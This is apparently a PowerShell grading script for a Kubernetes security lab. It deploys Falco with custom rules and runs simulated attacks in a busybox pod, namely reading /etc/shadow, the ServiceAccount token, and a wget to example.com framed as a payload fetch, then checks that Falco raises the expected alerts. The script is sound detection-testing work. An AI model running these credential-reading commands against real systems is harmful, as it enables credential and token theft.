param([ValidateSet('start', 'solution')] [string]$Dir = 'start')
. "$PSScriptRoot/../_lib.ps1"
Set-Location $PSScriptRoot
Test-Cluster

Write-Step "Falco с правилами из $Dir/custom-rules.yaml"
& "$PSScriptRoot/install-falco.ps1" -RulesFile "$PSScriptRoot/$Dir/custom-rules.yaml" | Out-Null
kubectl -n falco rollout status ds/falco --timeout=180s | Out-Null
if ($LASTEXITCODE -ne 0) { Fail 'Falco не поднялся'; kubectl -n falco logs ds/falco --tail=30; Complete-Lab 'Lab 08' }
$loaded = Wait-Until { (kubectl -n falco logs ds/falco -c falco 2>$null | Out-String) -match 'Starting health webserver|Opening .*capture|Loaded event sources' } 90 'falco started'
if ($loaded) { Pass 'Falco запущен' } else { Fail 'Falco не стартовал'; kubectl -n falco logs ds/falco -c falco --tail=30 }

Write-Step 'Поднимаем "жертву" в lab08'
kubectl create ns lab08 --dry-run=client -o yaml | kubectl apply -f - | Out-Null
kubectl -n lab08 delete pod victim --ignore-not-found --wait | Out-Null
kubectl -n lab08 run victim --image=busybox:1.37 --restart=Never -- sleep infinity | Out-Null
kubectl -n lab08 wait --for=condition=Ready pod/victim --timeout=90s | Out-Null
Start-Sleep -Seconds 5

Write-Step 'Атакуем'
$since = (Get-Date).ToUniversalTime().ToString('yyyy-MM-ddTHH:mm:ssZ')
Info 'cat /etc/shadow'
kubectl -n lab08 exec victim -- cat /etc/shadow *> $null
Info 'wget куда-то наружу (качаем "пейлоад")'
kubectl -n lab08 exec victim -- wget -q -T 2 -O /dev/null http://example.com *> $null
Info 'cat токена ServiceAccount'
kubectl -n lab08 exec victim -- cat /var/run/secrets/kubernetes.io/serviceaccount/token *> $null

Write-Step 'Что увидел Falco'
$expect = @(
    @{ Rule = 'Read sensitive file untrusted'; What = 'встроенное правило: чтение /etc/shadow' },
    @{ Rule = 'Lab08 network tool in container'; What = 'твоё правило: сетевая утилита' },
    @{ Rule = 'Lab08 service account token read'; What = 'твоё правило: чтение токена SA' }
)
$logs = ''
Wait-Until {
    $script:logs = kubectl -n falco logs ds/falco -c falco --since-time=$since 2>$null | Out-String
    ($expect | Where-Object { $script:logs -notmatch [regex]::Escape($_.Rule) }).Count -eq 0
} 45 'all alerts' | Out-Null
# Falco пишет алерты JSON-строками (json_output=true): {"rule": "...", "priority": "...", "output": "..."}
$alerts = $logs -split "`n" | Where-Object { $_.TrimStart().StartsWith('{') } |
    ForEach-Object { try { $_ | ConvertFrom-Json } catch {} }
foreach ($e in $expect) {
    $a = $alerts | Where-Object { $_.rule -eq $e.Rule } | Select-Object -First 1
    if ($a) {
        Pass "$($e.What)"
        $text = "[$($a.priority)] $($a.output)"
        Info $text.Substring(0, [math]::Min(160, $text.Length))
    } else { Fail "$($e.What): алерта '$($e.Rule)' нет" }
}

Complete-Lab 'Lab 08'
